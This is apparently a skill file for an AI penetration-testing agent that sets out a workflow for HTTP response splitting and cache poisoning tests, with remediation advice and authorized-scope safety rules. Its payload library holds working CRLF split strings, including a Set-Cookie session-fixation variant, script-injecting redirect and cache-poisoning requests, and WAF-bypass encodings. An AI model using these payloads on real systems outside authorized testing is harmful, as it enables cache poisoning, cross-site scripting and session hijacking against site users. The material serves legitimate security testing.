---
skill: http-response-splitting
name: HTTP Response Splitting Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-113]
tags: [vapt, injection, crlf, response-splitting, cache-poisoning]
inputs: [target, endpoints, parameter, proxy_cache_url]
outputs: [findings.json, poc/, evidence/]
---

# HTTP Response Splitting

## Purpose
Detect the advanced form of CRLF injection where an attacker injects an entire
second HTTP response into a single response stream, enabling cross-user
attacks via shared caches (cache poisoning), XSS, and session fixation.

## When to Use
- CRLF injection is already confirmed (see `05-crlf-injection.md`).
- Input reaches a `Location`, `Set-Cookie`, or `Content-Length` header.
- A reverse proxy / CDN / shared cache sits in front of the app.
- Redirect or error endpoints build headers from user input.

## Preconditions & Signals
- CRLF injection confirmed at the header-building layer.
- Presence of a caching layer (check `Age`, `X-Cache`, `CF-Cache-Status`,
  `Via`, `X-Varnish`).
- The app does not strip `\r\n` after encoding.

## Agent Workflow
1. **Confirm CRLF first** — injection must reach a header.
2. **Identify the split point** — the header whose value you control
   (`Location`, `Set-Cookie`, `Content-Type`, custom).
3. **Craft the split payload** — inject `Content-Length: 0`, blank line,
   then a full HTTP response.
4. **Direct test** — observe whether a second response appears in the same
   TCP connection.
5. **Cache test** — send the poisoned request through the cache, then request
   the same URL from a clean client; check for the injected content.
6. **Victim simulation** — use a second clean session/curl instance.
7. **Evidence** — raw bytes of the split response, cache-hit response,
   victim response.

## Payload Library

**Basic split (single request → two responses)**
```
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<html>pwned</html>
```

**Split with Set-Cookie**
```
%0d%0aSet-Cookie:%20session=attacker%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0a%0d%0a
```

**Split via redirect parameter**
```
/redirect?url=https://good.example%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>
```

**Cache-poisoning variant (poison then serve)**
```http
GET /home?lang=en%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.cookie)</script> HTTP/1.1
Host: target.example
```
Then:
```http
GET /home?lang=en HTTP/1.1
Host: target.example
```
Check whether the cached response contains the script.

**Double-encoded (WAF bypass)**
```
%250d%250aContent-Length:%25200%250d%250a%250d%250aHTTP/1.1%2520200%2520OK...
```

**Unicode / overlong CRLF**
```
%E5%98%8A%E5%98%8D
%c0%8d%c0%8a
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Second `HTTP/1.1 200 OK` in one response stream | Response splitting confirmed |
| Cache returns attacker content to clean client | Cache poisoning confirmed |
| `Set-Cookie` injected and stored | Session fixation confirmed |
| Script executes in victim context | XSS confirmed |

## False Positives
- Server buffers/normalises response — split fails.
- Cache present but does not cache the affected URL.
- WAF blocks the payload.
- Only reflection in body, not headers.

## Tooling
`Burp Suite` (Repeater + HTTP/1.1 raw), `crlfuzz`, `nuclei -t crlf`,
custom Python raw-socket client, `interactsh`, second clean curl instance.

## Reporting
Endpoint, payload, raw split response, cache evidence, victim-side evidence,
impact (XSS, session fixation, cache poisoning, defacement).

## Remediation
- Strip CR/LF from all header values.
- Use framework APIs that encode headers.
- Do not build `Location`/`Set-Cookie` from user input without validation.
- Include query strings in cache keys; set `Vary` correctly.
- Deploy WAF rules for CRLF patterns as defence-in-depth.

## Safety & Rules
- Authorized scope only.
- Never poison a shared cache used by production users; use a test path
  or a staging environment.
- Use a test account and test cookie for session-fixation proof.
- Revert any poisoned cache entry immediately after the test.
- Log all requests and cache states.

## References
- OWASP: "HTTP Response Splitting"
- CWE-113
- PortSwigger: "HTTP response splitting"
- Klein (2004): "Divide and Conquer: HTTP Response Splitting"